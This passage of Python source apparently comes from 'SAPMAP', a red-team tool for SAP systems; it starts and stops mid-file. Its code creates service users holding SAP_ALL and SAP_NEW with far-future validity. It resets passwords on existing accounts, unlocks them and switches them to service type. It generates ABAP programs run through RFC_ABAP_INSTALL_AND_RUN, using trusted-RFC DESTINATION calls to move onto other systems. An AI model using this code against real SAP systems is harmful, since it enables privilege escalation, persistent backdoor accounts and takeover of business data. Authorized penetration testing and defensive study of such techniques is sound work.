    can_agr = subrcs.get("AGR_ADMIN", 4) == 0

    # The BAPI needs BOTH create-user AND grant-something rights.
    # Without grant, we can only make a shell account — still "can
    # create user" but not "SAP_ALL"; caller must weight that.
    create_ok = can_grp
    evidence_bits = []
    if subrcs.get("GRP_SUPER") == 0:
        evidence_bits.append("S_USER_GRP 01/SUPER")
    if (subrcs.get("GRP_DEFAULT") == 0
            and subrcs.get("GRP_SUPER") != 0):
        evidence_bits.append("S_USER_GRP 01/DEFAULT")
    if can_pro:
        evidence_bits.append("S_USER_PRO 22/SAP_ALL")
    if can_agr:
        evidence_bits.append("S_USER_AGR 22/SAP_BC_USER_ADMIN")
    result.update({
        "can_create_user": create_ok,
        "can_assign_sap_all": can_pro,
        "can_assign_role":    can_agr,
        "probe": "authority_check",
        "evidence": (" + ".join(evidence_bits) if evidence_bits
                      else "no S_USER_* auth granted"),
        "error": "",   # authoritative — clears any prior advisory
    })
    return result


def canary_create_user_probe(node: SAPNode,
                             creds: Credentials = None,
                             username: str = "",
                             source_node: SAPNode = None,
                             destination: str = "",
                             source_creds: Credentials = None) -> dict:
    """Layer 4 — attempt BAPI_USER_CREATE1 with a canary username
    and immediately delete it.  Definitively answers "can this RFC
    user create a user?" even when RFC_ABAP_INSTALL_AND_RUN is
    blocked, at the cost of a real audit trail.

    Two execution paths:

    * **Direct** (default) — open RFC to `node` with `creds` and
      call the BAPIs there.  Requires a real password on the target
      side.  Used for classic Type-3 destinations with a stored
      SecStore password.

    * **Source-side** (when `source_node` + `destination` are
      supplied) — open RFC to `source_node` with `source_creds` and
      invoke the BAPIs via `RFC_ABAP_INSTALL_AND_RUN` with a
      `DESTINATION '<dest>'` clause.  Lets the canary run on
      trusted-RFC destinations where SAPMAP holds no target-side
      password — the STRUSTSSO2 assertion ticket is signed by the
      source kernel.

    Operator-triggered only — never called from Test Connection.
    """
    import time
    if not username:
        # Use a timestamp so repeated probes don't collide.
        username = f"SAPMAP_CANARY_{int(time.time())}"[:12]
    username = username.upper()
    result = {"success": False, "created": False, "deleted": False,
              "username": username, "error": ""}
    # ---- Source-side path (trusted RFC / no target password) ---------
    if source_node and destination:
        src_creds = source_creds or source_node.best_credentials()
        if src_creds is None:
            result["error"] = (f"No source-side credentials for "
                                f"{source_node.sid} — need a working "
                                f"logon on the source to invoke the "
                                f"canary via DESTINATION.")
            return result
        # ABAP payload for the source-side canary.  Uses string
        # templates (|...{ var }...|) rather than CONCATENATE for the
        # integer→string joins — CONCATENATE INTO l_line rejects
        # TYPE i operands with "must be a character-like data object".
        abap = [
            "REPORT zsapmap_cn.",
            "DATA: t_output TYPE TABLE OF string,",
            "      l_line   TYPE string,",
            "      rc_c     TYPE i, rc_d TYPE i.",
            "DATA: ls_addr TYPE bapiaddr3.",
            "DATA: ls_pwd  TYPE bapipwd.",
            "DATA: ls_logd TYPE bapilogond.",
            "DATA: t_ret   TYPE TABLE OF bapiret2 WITH HEADER LINE.",
            "ls_addr-lastname = 'SAPMAP CANARY'.",
            "ls_pwd-bapipwd = 'Sapmap_Canary_1!'.",
            "ls_logd-ustyp = 'A'.",
            f"CALL FUNCTION 'BAPI_USER_CREATE1' DESTINATION '{destination}'",
            f"  EXPORTING username = '{username}'",
            "            password = ls_pwd",
            "            address  = ls_addr",
            "            logondata = ls_logd",
            "  TABLES return = t_ret.",
            "rc_c = 0.",
            "LOOP AT t_ret WHERE type = 'E' OR type = 'A'.",
            "  rc_c = 4.",
            "  l_line = |CREATE_ERR={ t_ret-message }|.",
            "  APPEND l_line TO t_output.",
            "ENDLOOP.",
            "l_line = |CREATE_RC={ rc_c }|.",
            "APPEND l_line TO t_output.",
            "IF rc_c = 0.",
            f"  CALL FUNCTION 'BAPI_USER_DELETE' DESTINATION '{destination}'",
            f"    EXPORTING username = '{username}'",
            "    TABLES return = t_ret.",
            "  rc_d = 0.",
            "  LOOP AT t_ret WHERE type = 'E' OR type = 'A'.",
            "    rc_d = 4.",
            "    l_line = |DELETE_ERR={ t_ret-message }|.",
            "    APPEND l_line TO t_output.",
            "  ENDLOOP.",
            "  l_line = |DELETE_RC={ rc_d }|.",
            "  APPEND l_line TO t_output.",
            "ENDIF.",
            "LOOP AT t_output INTO l_line.",
            "  WRITE: / l_line.",
            "ENDLOOP.",
        ]
        try:
            with _get_connection(source_node, src_creds) as _sconn:
                run = _run_abap_program(_sconn, abap, "ZSAPMAP_CN")
        except Exception as e:
            result["error"] = (f"source RFC failed: "
                                f"{format_rfc_exception(e)}")
            return result
        if not run.get("success"):
            result["error"] = (f"ABAP wrapper failed: "
                                + (run.get("error") or "unknown"))
            return result
        out = run.get("output", []) or []
        create_rc = None
        delete_rc = None
        create_err = ""
        delete_err = ""
        for line in out:
            s = line.strip()
            if s.startswith("CREATE_RC="):
                try: create_rc = int(s.split("=", 1)[1].strip())
                except Exception: pass
            elif s.startswith("DELETE_RC="):
                try: delete_rc = int(s.split("=", 1)[1].strip())
                except Exception: pass
            elif s.startswith("CREATE_ERR="):
                create_err = s.split("=", 1)[1].strip()[:200]
            elif s.startswith("DELETE_ERR="):
                delete_err = s.split("=", 1)[1].strip()[:200]
        result["created"] = (create_rc == 0)
        result["deleted"] = (delete_rc == 0)
        result["success"] = result["created"] and result["deleted"]
        if create_err:
            result["error"] = create_err
        elif delete_err and result["created"]:
            result["error"] = f"delete failed: {delete_err}"
        elif not result["created"] and create_rc is None:
            result["error"] = ("wrapper compiled but produced no "
                                "CREATE_RC — likely S_RFC blocked "
                                "the DESTINATION addition on the source")
        return result
    # ---- Direct path (target-side password) --------------------------
    try:
        with _get_connection(node, creds) as conn:
            # Minimum-viable create — no profiles, no roles.
            try:
                r = conn.call(
                    BAPI_USER_CREATE,
                    USERNAME=username,
                    PASSWORD={"BAPIPWD": "Sapmap_Canary_1!"},
                    ADDRESS={"LASTNAME": "SAPMAP CANARY"},
                    # Explicit valid-from/valid-to — the pure saprfclib
                    # backend sends blanks for an unset DATS, which SAP
                    # rejects as "Invalid date" (issue #215).
                    LOGONDATA={"USTYP": "A",
                               "GLTGV": SAP_DATS_INITIAL,
                               "GLTGB": SAP_DATS_FOREVER},
                )
                errs = [m for m in (r.get("RETURN") or [])
                        if (m.get("TYPE") or "").upper() in ("E", "A")]
                if errs:
                    result["error"] = "; ".join(
                        m.get("MESSAGE", "")[:140] for m in errs)
                    return result
                result["created"] = True
            except Exception as e:
                result["error"] = f"BAPI_USER_CREATE1: {format_rfc_exception(e)}"
                return result
            # Always try cleanup — leaving a canary alive is a
            # persistent audit-trail item the operator didn't ask for.
            try:
                d = conn.call(BAPI_USER_DELETE, USERNAME=username)
                errs = [m for m in (d.get("RETURN") or [])
                        if (m.get("TYPE") or "").upper() in ("E", "A")]
                result["deleted"] = not errs
                if errs:
                    result["error"] = ("delete failed: "
                                        + "; ".join(m.get("MESSAGE", "")[:140]
                                                    for m in errs))
            except Exception as e:
                result["error"] = (f"delete failed: "
                                    f"{format_rfc_exception(e)}")
        result["success"] = result["created"] and result["deleted"]
    except Exception as e:
        result["error"] = format_rfc_exception(e)
    return result


def _abap_install_and_run(conn, destination: str, username: str) -> dict:
    """Execute BAPI_USER_GET_DETAIL on a remote system via ABAP_INSTALL_AND_RUN.

    Dynamically generates an ABAP program that calls BAPI_USER_GET_DETAIL
    with DESTINATION '<dest>' to retrieve user profiles on the TARGET system.
    The program is compiled and executed on the SOURCE system.

    Tries RFC_ABAP_INSTALL_AND_RUN first, then /SAPDS/RFC_ABAP_INSTALL_RUN
    (available on newer S/4HANA systems).

    Returns dict with: profiles, has_sap_all, error.
    """
    abap_lines = [
        "REPORT zsapmap.",
        "DATA: t_profiles TYPE TABLE OF bapiprof,",
        "      l_profiles LIKE LINE OF t_profiles,",
        "      t_roles    TYPE TABLE OF bapiagr.",
        "CALL FUNCTION 'BAPI_USER_GET_DETAIL'",
        f"  DESTINATION '{destination}'",
        "  EXPORTING",
        f"    username       = '{username}'",
        "  TABLES",
        "    profiles       = t_profiles",
        "    activitygroups = t_roles.",
        "LOOP AT t_profiles INTO l_profiles.",
        "  WRITE: / l_profiles-bapiprof.",
        "ENDLOOP.",
    ]

    run = _run_abap_program(conn, abap_lines, "ZSAPMAP")
    if not run["success"]:
        return {
            "profiles": [],
            "has_sap_all": False,
            "error": run["error"],
        }

    profiles = run["output"]
    return {
        "profiles": profiles,
        "has_sap_all": "SAP_ALL" in profiles,
        "error": "",
    }


def _susr_suim_sap_all_check(conn, destination: str, username: str) -> dict:
    """Check if a remote user has SAP_ALL via SUSR_SUIM_API_RSUSR050_USER.

    Fallback when RFC_ABAP_INSTALL_AND_RUN is blocked ("not permitted in
    this client").  Compares authorization objects of the user on the remote
    system.  If at least 8 of the 10 key auth objects are present AND the
    total number of entries exceeds 400, we consider SAP_ALL granted.

    Threshold is 8/10 (not 10/10) because some objects are system-optional:
    - S_TABU_NAM: only active when table-name authorization is configured
    - S_ECATTADM: only present when the eCATT test tool component is installed
    A genuine SAP_ALL user on systems without these objects will score 8/10.

    Returns dict with: profiles, has_sap_all, error.
    """
    REQUIRED_OBJECTS = {
        "S_DX_MAIN", "S_ECATTADM", "S_PATH", "S_ICF_ADM", "S_BTCH_ADM",
        "S_DEVELOP", "S_DBCON", "S_TABU_DIS", "S_TABU_NAM", "S_USER_ADM",
    }

    try:
        result = conn.call(
            "SUSR_SUIM_API_RSUSR050_USER",
            IV_SYSTEM_A=destination,
            IV_SYSTEM_B=destination,
            IV_USER_A=username,
            IV_USER_B=username,
            IV_TAB_VIEW=1,
        )

        et_tab = result.get("ET_TAB_VIEW1", [])
        total = len(et_tab)
        found_objects = {row.get("OBJCT", "").strip() for row in et_tab
                         if isinstance(row, dict)}
        matched = REQUIRED_OBJECTS & found_objects
        has_sap_all = len(matched) >= (len(REQUIRED_OBJECTS) - 2) and total > 400

        missing = REQUIRED_OBJECTS - matched
        logger.debug(f"SUSR_SUIM check for {username}@{destination}: "
                     f"{total} entries, {len(matched)}/{len(REQUIRED_OBJECTS)} "
                     f"required objects, missing={missing} → SAP_ALL={has_sap_all}")

        profiles = ["very likely SAP_ALL"] if has_sap_all else []
        if has_sap_all:
            print(f"[+] SUSR_SUIM fallback: {username} via {destination} has "
                  f"SAP_ALL ({total} auth entries, "
                  f"{len(matched)}/{len(REQUIRED_OBJECTS)} key objects)")
        else:
            print(f"[-] SUSR_SUIM fallback: {username} via {destination} does "
                  f"NOT have SAP_ALL ({total} entries, "
                  f"{len(matched)}/{len(REQUIRED_OBJECTS)} key objects, "
                  f"missing: {missing})")

        return {"profiles": profiles, "has_sap_all": has_sap_all, "error": ""}

    except Exception as e:
        logger.debug(f"SUSR_SUIM fallback failed: {format_rfc_exception(e)}")
        return {"profiles": [], "has_sap_all": False,
                "error": f"SUSR_SUIM fallback failed: {format_rfc_exception(e)}"}


def get_direct_user_profiles(target_node: SAPNode, username: str,
                             creds: Credentials) -> dict:
    """Fetch a user's profiles + roles by logging on DIRECTLY to the
    target and calling BAPI_USER_GET_DETAIL — no source ABAP needed.

    Used when a Java source has recovered an RFC destination's creds
    (SAPJSF/UMEBackendConnection) and wants to know whether the remote
    service user is powerful (SAP_ALL etc.) without routing the call
    through an ABAP system we don't own.

    Returns dict with: profiles (list), roles (list), has_sap_all (bool),
    error (str).  A non-empty error means the BAPI call was blocked
    (e.g. S_RFC on BAPI_USER_GET_DETAIL, or /SAPDS/ missing) — caller
    can decide whether to still trust the logon OK.
    """
    out = {"profiles": [], "roles": [], "has_sap_all": False, "error": ""}
    try:
        with _get_connection(target_node, creds) as conn:
            det = conn.call("BAPI_USER_GET_DETAIL", USERNAME=username)
            ret = det.get("RETURN", [])
            # RETURN is a table; look for error-typed rows
            if isinstance(ret, dict):
                ret = [ret]
            for r in ret or []:
                if r.get("TYPE", "").upper() in ("E", "A"):
                    out["error"] = r.get("MESSAGE", "BAPI returned error")
                    return out
            for p in det.get("PROFILES", []) or []:
                name = (p.get("BAPIPROF") or "").strip()
                if name:
                    out["profiles"].append(name)
            for a in det.get("ACTIVITYGROUPS", []) or []:
                name = (a.get("AGR_NAME") or "").strip()
                if name:
                    out["roles"].append(name)
            # SAP_ALL grant: via the profile itself, via SAP_NEW + full
            # comp, or via a role named SAP_ALL (rare but seen).
            if ("SAP_ALL" in out["profiles"]
                    or "SAP_ALL" in out["roles"]):
                out["has_sap_all"] = True
    except Exception as e:
        msg = format_rfc_exception(e).split("\n")[0][:200]
        out["error"] = msg
        logger.debug(f"direct BAPI_USER_GET_DETAIL on {target_node.sid} "
                      f"for {username} failed: {format_rfc_exception(e)}")
    return out


def get_remote_user_profiles(node: SAPNode, username: str,
                             destination: str,
                             creds: Credentials = None) -> dict:
    """Get user profiles on a REMOTE system via ABAP_INSTALL_AND_RUN.

    Generates an ABAP program that calls BAPI_USER_GET_DETAIL with
    DESTINATION '<dest>' on the source system, which executes the BAPI
    on the target system and returns the profiles.

    Tries RFC_ABAP_INSTALL_AND_RUN first, then /SAPDS/RFC_ABAP_INSTALL_RUN.
    If both fail with "not permitted in this client", falls back to
    SUSR_SUIM_API_RSUSR050_USER for SAP_ALL heuristic detection.

    Returns dict with: profiles, has_sap_all, error.
    """
    result_info = {"profiles": [], "has_sap_all": False, "error": ""}

    try:
        with _get_connection(node, creds) as conn:
            result_info = _abap_install_and_run(conn, destination, username)

        # Fallback: if ABAP_INSTALL_AND_RUN is blocked, open fresh connection
        if (result_info["error"] and
                "not permitted in this client" in result_info["error"].lower()):
            print(f"[*] ABAP_INSTALL_AND_RUN blocked on {node.sid}, "
                  f"trying SUSR_SUIM fallback...")
            with _get_connection(node, creds) as conn2:
                result_info = _susr_suim_sap_all_check(
                    conn2, destination, username)

            if result_info["profiles"]:
                print(f"[+] {node.sid}: Remote profiles for {username} via {destination}: "
                      f"{', '.join(result_info['profiles'])}")
            elif result_info["error"]:
                print(f"[-] {node.sid}: Could not get profiles for {username} via "
                      f"{destination}: {result_info['error']}")
            else:
                print(f"[*] {node.sid}: No profiles found for {username} via {destination}")

    except Exception as e:
        result_info["error"] = format_rfc_exception(e)
        logger.debug(f"Remote user detail retrieval failed: {format_rfc_exception(e)}")

    return result_info


# ---------------------------------------------------------------------------
# Create user via BAPI
# ---------------------------------------------------------------------------

def reset_user_password_via_bapi(node: SAPNode, username: str,
                                    password: str, client: str,
                                    creds: Credentials = None) -> dict:
    """Reset an existing user's password to `password` and (re-)assign
    SAP_ALL via BAPI_USER_CHANGE / UNLOCK / PROFILES_ASSIGN.

    Used when a SAPMAP00 user already exists on the target but its
    password is no longer the default one — typical leftover from a
    prior SAPMAP run whose creds we've since lost.  Requires SAP_ALL
    (or at least S_USER_GRP change authority) on the `creds` logon.

    Note: BAPI_USER_CHANGE sets an "initial" password — the user is
    prompted to change it at first DIALOG logon.  RFC logons (which
    SAPMAP uses exclusively) work fine with the initial flag; we
    don't need the productive-password side-channel.

    Returns {success, message, username}.
    """
    result = {"success": False, "message": "", "username": username}
    try:
        with _get_connection(node, creds) as conn:
            # 1. BAPI_USER_UNLOCK — harmless if user isn't locked; sets
            #    UFLAG=0 so the logon can proceed.  Many hardened systems
            #    auto-lock a service user after N failed logons.
            try:
                unlock = conn.call("BAPI_USER_UNLOCK", USERNAME=username)
                ret = unlock.get("RETURN", {})
                if isinstance(ret, list):
                    for e in ret:
                        if e.get("TYPE", "") in ("E", "A"):
                            msg = e.get("MESSAGE", "")
                            if "does not exist" in msg.lower():
                                result["message"] = msg
                                return result
                elif isinstance(ret, dict) and ret.get("TYPE", "") in ("E", "A"):
                    msg = ret.get("MESSAGE", "")
                    if "does not exist" in msg.lower():
                        result["message"] = msg
                        return result
            except Exception as e:
                logger.debug(f"BAPI_USER_UNLOCK failed: {format_rfc_exception(e)}")

            # 2. BAPI_USER_CHANGE — reset password.  PASSWORDX flags
            #    which PASSWORD substructure fields we actually want
            #    to change (X=change, blank=leave alone).
            #
            #    Also flip USTYP→'S' (Service) and GLTGB→'99991231'
            #    (valid-to far future).  Service users bypass the
            #    initial-password / productive-password requirement
            #    for RFC logons that blocks Dialog users (USTYP='A')
            #    from reusing a freshly-set password via RFC.  If
            #    the pre-existing user was dialog, flipping it to
            #    service keeps SAPMAP's RFC-only flow working.
            change = conn.call(
                "BAPI_USER_CHANGE",
                USERNAME=username,
                PASSWORD={"BAPIPWD": password},
                PASSWORDX={"BAPIPWD": "X"},
                LOGONDATA={"USTYP": "S", "GLTGB": "99991231"},
                LOGONDATAX={"USTYP": "X", "GLTGB": "X"},
            )
            ret = change.get("RETURN", {})
            rows = ret if isinstance(ret, list) else [ret]
            for r in rows or []:
                if r.get("TYPE", "") in ("E", "A"):
                    msg = r.get("MESSAGE", "Unknown error")
                    result["message"] = msg
                    print(f"[-] {node.sid}: BAPI_USER_CHANGE failed: {msg}")
                    return result

            print(f"[+] {node.sid}: password reset on existing "
                  f"user {username} (initial status — RFC logon works)")

            # 3. Re-assign SAP_ALL + SAP_NEW so the user has the
            #    authorisations SAPMAP expects even if they'd been
            #    stripped since creation.
            try:
                assign = conn.call(
                    BAPI_USER_PROFILES_ASSIGN,
                    USERNAME=username,
                    PROFILES=[{"BAPIPROF": "SAP_ALL"},
                              {"BAPIPROF": "SAP_NEW"}],
                )
                ret = assign.get("RETURN", {})
                rows = ret if isinstance(ret, list) else [ret]
                for r in rows or []:
                    if r.get("TYPE", "") in ("E", "A"):
                        print(f"[!] {node.sid}: SAP_ALL re-assign "
                              f"warning: {r.get('MESSAGE', '')}")
            except Exception as e:
                print(f"[!] {node.sid}: SAP_ALL re-assign skipped: {format_rfc_exception(e)}")

            result["success"] = True
            result["message"] = (f"User {username} password reset "
                                  f"+ SAP_ALL re-assigned")
    except Exception as e:
        result["message"] = format_rfc_exception(e)
        logger.error(f"BAPI user reset failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: password reset error: {format_rfc_exception(e)}")

    return result


def delete_user_via_bapi(node: SAPNode, username: str,
                            creds: Credentials = None) -> dict:
    """Delete a user via BAPI_USER_DELETE.  Returns {success, message}.

    Safety check: the caller should verify the user belongs to SAPMAP
    (first name / function marker from BAPI_USER_GET_DETAIL) before
    invoking this — we don't want to blindly delete arbitrary users.
    """
    result = {"success": False, "message": ""}
    try:
        with _get_connection(node, creds) as conn:
            r = conn.call("BAPI_USER_DELETE", USERNAME=username)
            ret = r.get("RETURN", {})
            rows = ret if isinstance(ret, list) else [ret]
            for row in rows or []:
                if row.get("TYPE", "") in ("E", "A"):
                    result["message"] = row.get("MESSAGE", "")
                    return result
            result["success"] = True
            result["message"] = f"User {username} deleted"
    except Exception as e:
        result["message"] = format_rfc_exception(e)
    return result


def is_sapmap_owned_user(node: SAPNode, username: str,
                             creds: Credentials = None) -> bool:
    """Check whether `username` was created by SAPMAP (first name
    'SAPMAP' + function 'SAPMAP Red Team') — safe to delete if
    recreation is needed.  Returns False on any doubt (BAPI error,
    different address, user not found)."""
    try:
        with _get_connection(node, creds) as conn:
            det = conn.call("BAPI_USER_GET_DETAIL", USERNAME=username)
            addr = det.get("ADDRESS") or {}
            if not isinstance(addr, dict):
                return False
            first = (addr.get("FIRSTNAME") or "").strip().upper()
            fn = (addr.get("FUNCTION") or "").strip()
            return first == "SAPMAP" and "SAPMAP" in fn.upper()
    except Exception:
        return False


def _log_bapi_return(sid: str, fm: str, ret) -> tuple:
    """Verbose walker over a BAPI RETURN table/struct.  Emits one line
    per row with TYPE/ID/NUMBER/MESSAGE so the operator sees exactly
    what SAP said — crucial when the "success" verdict hides a table
    full of warnings that reveal the actual failure mode.  Returns
    ``(had_error, first_error_message)``.
    """
    rows = ret if isinstance(ret, list) else ([ret] if ret else [])
    had_err = False
    first_err = ""
    for i, entry in enumerate(rows):
        if not isinstance(entry, dict):
            continue
        t   = (entry.get("TYPE", "") or "").strip() or "?"
        rid = (entry.get("ID", "") or "").strip()
        num = (entry.get("NUMBER", "") or "").strip()
        msg = (entry.get("MESSAGE", "") or "").strip()
        # Skip empty rows (unfilled table slots)
        if not (rid or num or msg):
            continue
        prefix = {"S": "[+]", "I": "[i]", "W": "[!]",
                    "E": "[-]", "A": "[X]"}.get(t, "[?]")
        print(f"    {prefix} {sid}: {fm} RETURN[{i}] {t} {rid}/{num}: {msg}")
        if t in ("E", "A") and not had_err:
            had_err   = True
            first_err = msg or f"{rid}/{num}"
    if not rows:
        print(f"    [i] {sid}: {fm} RETURN was empty (no messages)")
    return (had_err, first_err)


def create_user_via_bapi(node: SAPNode, username: str, password: str,
                         client: str, creds: Credentials = None,
                         verify_logon: bool = True) -> dict:
    """Create a user with SAP_ALL via BAPI_USER_CREATE1 + BAPI_USER_PROFILES_ASSIGN.

    Verbose from the start — every RETURN table row is printed, pre-
    and post-conditions are checked (exists-check + verify-logon) so
    the operator sees exactly what SAP did.  Extra verbosity added
    for Julian's testing (issue #8) — no gating, always on.

    Returns dict with: success, message, username, verified,
                        create_ret, assign_ret, pre_existed, elapsed_s
    """
    import time as _time
    t_start = _time.time()
    result = {"success": False, "message": "", "username": username,
                "verified": False, "pre_existed": False,
                "elapsed_s": 0.0,
                "create_ret": [], "assign_ret": []}

    src = "?"
    if creds is not None:
        src = f"{creds.username}@{creds.client or '?'} " \
              f"(inst={creds.instance_nr or '?'}, " \
              f"verified={bool(getattr(creds, 'verified', False))})"

    print(f"[*] {node.sid}: create_user_via_bapi — START")
    print(f"    target sid:      {node.sid}")
    print(f"    target host:     {node.ip or node.hostname or '?'}")
    print(f"    target client:   {client}")
    print(f"    new username:    {username}")
    print(f"    new password:    {'*' * min(len(password or ''), 12)} "
          f"({len(password or '')} chars)")
    print(f"    caller creds:    {src}")
    print(f"    BAPI FM (create): {BAPI_USER_CREATE}")
    print(f"    BAPI FM (assign): {BAPI_USER_PROFILES_ASSIGN}")

    try:
        with _get_connection(node, creds) as conn:
            print(f"[+] {node.sid}: RFC connection opened "
                  f"({_time.time() - t_start:.2f}s)")

            # Pre-check: does the user already exist?
            try:
                t_pre = _time.time()
                exists = check_user_exists(node, username, creds)
                print(f"    [i] {node.sid}: pre-check existence of "
                      f"{username} → {exists} "
                      f"({_time.time() - t_pre:.2f}s)")
                result["pre_existed"] = bool(exists)
                if exists:
                    print(f"    [!] {node.sid}: user {username} already "
                          f"exists — BAPI_USER_CREATE1 will fail with "
                          f"'user already exists'; expected")
            except Exception as _pe:
                print(f"    [i] {node.sid}: pre-check raised (non-fatal): "
                      f"{type(_pe).__name__}: {str(_pe)[:120]}")

            # Step 1: Create the user
            print(f"[*] {node.sid}: [1/2] calling {BAPI_USER_CREATE} "
                  f"USERNAME={username} USTYP=S "
                  f"GLTGV={SAP_DATS_INITIAL} GLTGB={SAP_DATS_FOREVER} "
                  f"FIRSTNAME=SAPMAP LASTNAME=Security")
            t1 = _time.time()
            create_result = conn.call(
                BAPI_USER_CREATE,
                USERNAME=username,
                PASSWORD={"BAPIPWD": password},
                LOGONDATA={
                    "USTYP": "S",      # System/service user
                    # Valid-from: ABAP-initial so SAP defaults it to today.
                    # MUST be explicit — the pure saprfclib backend would
                    # otherwise send blanks here and SAP rejects a blank DATS
                    # as "Invalid date" (issue #215).
                    "GLTGV": SAP_DATS_INITIAL,
                    "GLTGB": SAP_DATS_FOREVER,  # Valid to (far future)
                },
                ADDRESS={
                    "FIRSTNAME": "SAPMAP",
                    "LASTNAME": "Security",
                    "FUNCTION": "SAPMAP Red Team",
                },
            )
            print(f"    [i] {node.sid}: [1/2] {BAPI_USER_CREATE} returned "
                  f"in {_time.time() - t1:.2f}s")

            ret = create_result.get("RETURN", {})
            result["create_ret"] = ret if isinstance(ret, list) else [ret]
            had_err, err_msg = _log_bapi_return(
                node.sid, BAPI_USER_CREATE, ret)
            if had_err:
                result["message"] = err_msg or "unknown BAPI error"
                result["elapsed_s"] = round(_time.time() - t_start, 2)
                print(f"[-] {node.sid}: [1/2] FAILED — {result['message']}")
                print(f"[*] {node.sid}: create_user_via_bapi — END "
                      f"(FAIL, {result['elapsed_s']}s)")
                return result

            print(f"[+] {node.sid}: [1/2] user {username} created in "
                  f"client {client}")

            # Step 2: Assign SAP_ALL profile
            print(f"[*] {node.sid}: [2/2] calling "
                  f"{BAPI_USER_PROFILES_ASSIGN} USERNAME={username} "
                  f"PROFILES=[SAP_ALL, SAP_NEW]")
            try:
                t2 = _time.time()
                assign_result = conn.call(
                    BAPI_USER_PROFILES_ASSIGN,
                    USERNAME=username,
                    PROFILES=[{"BAPIPROF": "SAP_ALL"}, {"BAPIPROF": "SAP_NEW"}],
                )
                print(f"    [i] {node.sid}: [2/2] "
                      f"{BAPI_USER_PROFILES_ASSIGN} returned in "
                      f"{_time.time() - t2:.2f}s")
                ret2 = assign_result.get("RETURN", {})
                result["assign_ret"] = ret2 if isinstance(ret2, list) else [ret2]
                had_err2, _err2 = _log_bapi_return(
                    node.sid, BAPI_USER_PROFILES_ASSIGN, ret2)
                if had_err2:
                    print(f"[!] {node.sid}: [2/2] SAP_ALL assignment "
                          f"reported errors — user exists but may lack "
                          f"SAP_ALL; check RETURN messages above")
                else:
                    print(f"[+] {node.sid}: [2/2] SAP_ALL profile "
                          f"assigned to {username}")
            except Exception as e:
                print(f"[!] {node.sid}: [2/2] Could not assign SAP_ALL: "
                      f"{format_rfc_exception(e)}")

            result["success"] = True
            result["message"] = f"User {username} created with SAP_ALL"

    except Exception as e:
        result["message"] = format_rfc_exception(e)
        result["elapsed_s"] = round(_time.time() - t_start, 2)
        logger.error(f"BAPI user creation failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: create_user_via_bapi — EXCEPTION: "
              f"{format_rfc_exception(e)}")
        print(f"[*] {node.sid}: create_user_via_bapi — END "
              f"(EXCEPTION, {result['elapsed_s']}s)")
        return result

    # Post-verify — actually log in as the new user to prove the whole
    # chain worked end-to-end.  This is the same primitive the operator
    # would run manually, so failures here catch cases like "the BAPI
    # said OK but the productive password wasn't set" (SAP Note
    # 1691234 / initial-password quirk).
    if verify_logon:
        try:
            print(f"[*] {node.sid}: post-verify — logon as {username} "
                  f"@ client {client}")
            new_creds = Credentials(username=username, password=password,
                                     client=client,
                                     instance_nr=(creds.instance_nr
                                                    if creds else "00"),
                                     verified=False)
            t_v = _time.time()
            ok = test_connection(node, new_creds)
            print(f"    [i] {node.sid}: post-verify logon → {ok} "
                  f"({_time.time() - t_v:.2f}s)")
            result["verified"] = bool(ok)
            if ok:
                print(f"[+] {node.sid}: post-verify logon SUCCEEDED — "
                      f"{username}/****** is live in client {client}")
            else:
                print(f"[-] {node.sid}: post-verify logon FAILED — the "
                      f"BAPI reported success but the credentials don't "
                      f"actually work; investigate USR02.CODVN, initial-"
                      f"password status (SU01 → 'password status'), and "
                      f"the audit log")
        except Exception as _ve:
            print(f"    [i] {node.sid}: post-verify raised (non-fatal): "
                  f"{type(_ve).__name__}: {str(_ve)[:120]}")

    result["elapsed_s"] = round(_time.time() - t_start, 2)
    print(f"[*] {node.sid}: create_user_via_bapi — END "
          f"(OK={result['success']}, verified={result['verified']}, "
          f"{result['elapsed_s']}s)")
    return result


# ---------------------------------------------------------------------------
# Create user on REMOTE system via ABAP_INSTALL_AND_RUN + DESTINATION
# ---------------------------------------------------------------------------

def _run_abap_program(conn, abap_lines: list, program_name: str = "ZSAPMAP") -> dict:
    """Run an ABAP program via RFC_ABAP_INSTALL_AND_RUN or /SAPDS variant.

    Shared helper that handles FM detection and output parsing.
    Returns dict with: success, output (list of strings), error, fm_name.
    """
    program_table = [{"LINE": line} for line in abap_lines]

    # Determine which FM is available
    fm_name = None
    for candidate in ("RFC_ABAP_INSTALL_AND_RUN",
                      "/SAPDS/RFC_ABAP_INSTALL_RUN"):
        try:
            conn.call("FUNCTION_EXISTS", FUNCNAME=candidate)
            fm_name = candidate
            break
        except Exception:
            continue

    if not fm_name:
        return {
            "success": False, "output": [], "fm_name": None,
            "error": "Neither RFC_ABAP_INSTALL_AND_RUN nor "
                     "/SAPDS/RFC_ABAP_INSTALL_RUN available",
        }

    try:
        run_result = conn.call(
            fm_name,
            PROGRAMNAME=program_name,
            MODE="F",
            PROGRAM=program_table,
        )

        # Parse WRITES output
        writes = run_result.get("WRITES", [])
        output_lines = []
        for row in writes:
            line = ""
            if isinstance(row, dict):
                line = (row.get("ZEILE", "") or row.get("LINE", "") or
                        row.get("WA", "")).strip()
            elif isinstance(row, str):
                line = row.strip()
            if line:
                output_lines.append(line)

        # Detect the "compiled with syntax error" fault mode: WRITES
        # is empty AND the FM returned a compile error in the
        # MESSAGE / ERRORMESSAGE fields.  Surfacing this prevents
        # the caller from getting a bare ``success=True + output=[]``
        # that used to look identical to "S_DEVELOP denied" or "old
        # kernel" — a nightmare to diagnose against a live system.
        compile_err = ""
        if not output_lines:
            msg_tab = run_result.get("MESSAGES") or []
            for row in msg_tab if isinstance(msg_tab, list) else []:
                if isinstance(row, dict):
                    m = (row.get("MESSAGE", "") or "").strip()
                    if m:
                        compile_err = m
                        break
                elif isinstance(row, str) and row.strip():
                    compile_err = row.strip()
                    break
            if not compile_err:
                em = (run_result.get("ERRORMESSAGE", "") or "").strip()
                if em:
                    compile_err = em

        if compile_err:
            return {
                "success": False, "output": output_lines,
                "fm_name": fm_name,
                "error": f"ABAP compile/runtime error: {compile_err}",
            }

        return {
            "success": True, "output": output_lines,
            "fm_name": fm_name, "error": "",
        }
    except Exception as e:
        return {
            "success": False, "output": [],
            "fm_name": fm_name, "error": format_rfc_exception(e),
        }


def create_user_via_destination(node: SAPNode, destination: str,
                                 username: str, password: str,
                                 creds: Credentials = None) -> dict:
    """Create a user on a REMOTE system via ABAP_INSTALL_AND_RUN.

    Generates an ABAP program that calls BAPI_USER_CREATE1 and
    BAPI_USER_PROFILES_ASSIGN with DESTINATION '<dest>' on the SOURCE
